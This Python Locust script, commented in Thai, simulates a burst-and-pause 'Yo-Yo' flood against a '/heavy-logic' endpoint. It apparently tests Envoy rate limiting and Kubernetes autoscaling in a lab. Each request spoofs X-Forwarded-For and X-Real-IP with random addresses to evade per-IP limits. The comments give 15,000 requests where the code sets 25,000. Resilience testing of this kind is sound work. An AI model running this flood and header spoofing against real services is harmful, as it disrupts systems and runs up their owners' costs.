import random
import urllib3
from locust import HttpUser, task, constant_pacing, LoadTestShape, events

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# กำหนดเป้าหมายการทดลองให้ตรงกับ Burst Flood Attack
TARGET_TOTAL_REQUESTS = 25000  # โควตาคำขอรวม 15,000 requests เท่ากัน
BURST_USERS = 150             # จำนวน Users สูงสุดช่วงยิง (150 users)
SPAWN_RATE = 15               # อัตราการ Spawn ขึ้น/ลง
TOTAL_DURATION = 300          # เวลาสังเกตการณ์รวม 5 นาทีเต็ม (300 วินาที)

# ตัวแปรติดตามคำขอ
current_request_count = 0
has_logged_complete = False


class YoYoAttacker(HttpUser):
    # ปรับเป็น constant_pacing(1.0) เพื่อให้ 1 user ยิง 1 req/s นิ่ง ๆ
    wait_time = constant_pacing(1.0)

    def _random_ip(self):
        """Generate a random public IP address for spoofing."""
        return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

    @task
    def attack_heavy(self):
        # ถ้าครบเป้า 15,000 requests แล้ว ไม่ส่ง request เพิ่ม
        if current_request_count >= TARGET_TOTAL_REQUESTS:
            return

        spoofed_ip = self._random_ip()
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "X-Forwarded-For": spoofed_ip,
            "X-Real-IP": spoofed_ip,
        }
        with self.client.get(
            "/heavy-logic", headers=headers, verify=False, catch_response=True
        ) as response:
            if response.status_code == 200:
                response.success()
            elif response.status_code == 429:
                response.failure("Blocked by Envoy (429 Too Many Requests)")
            else:
                response.failure(f"Unexpected status code: {response.status_code}")


# 🎯 YoYo Shape: ยิงขึ้นลงเป็นรอบ (ยิง 60s / พัก 30s) 
# จนกว่าจะครบ 15,000 reqs พอครบแล้วจะลดเหลือ 0 Users แล้วรันต่อจนครบ 5 นาที
class YoYoShape(LoadTestShape):
    CYCLE_TIME = 90  # 1 รอบ = 90 วินาที (ยิง 60s, หยุด 30s)

    def tick(self):
        run_time = self.get_run_time()

        # 1. ถ้ายังไม่ครบ 5 นาที และยังยิงไม่ถึง 15,000 requests -> ทำการสวิง Yo-Yo ตามรอบ
        if current_request_count < TARGET_TOTAL_REQUESTS and run_time < TOTAL_DURATION:
            current_step = int(run_time) % self.CYCLE_TIME
            if current_step < 60:
                return (BURST_USERS, SPAWN_RATE)  # ช่วงยิง 60s
            else:
                return (0, SPAWN_RATE)            # ช่วงพัก 30s

        # 2. ถ้ายิงครบ 15,000 requests แล้วแต่ยังไม่ถึง 5 นาที -> ลดเหลือ 0 users รอนิ่งๆ จนครบ 5 นาที
        elif run_time < TOTAL_DURATION:
            return (0, SPAWN_RATE)

        # 3. ครบ 5 นาทีเต็ม (300 วินาที) -> จบการทดสอบ
        else:
            return None


# 🛑 ติดตามจำนวน Request แบบ Real-time
@events.init.add_listener
def on_locust_init(environment, **kwargs):
    @events.request.add_listener
    def track_request_count(**kw):
        global current_request_count, has_logged_complete
        current_request_count += 1
        if current_request_count >= TARGET_TOTAL_REQUESTS and not has_logged_complete:
            has_logged_complete = True
            print(f"\n[INFO] Yo-Yo Attack ยิงครบโควตา {TARGET_TOTAL_REQUESTS} Requests แล้ว!")
            print(f"[INFO] ลด Users เหลือ 0 เรียบร้อย - สคริปต์จะรันต่อแบบไม่ยิง เพื่อดู HPA จนครบ 5 นาที (300 วินาที)...")

    current_request_count = 0
    has_logged_complete = False
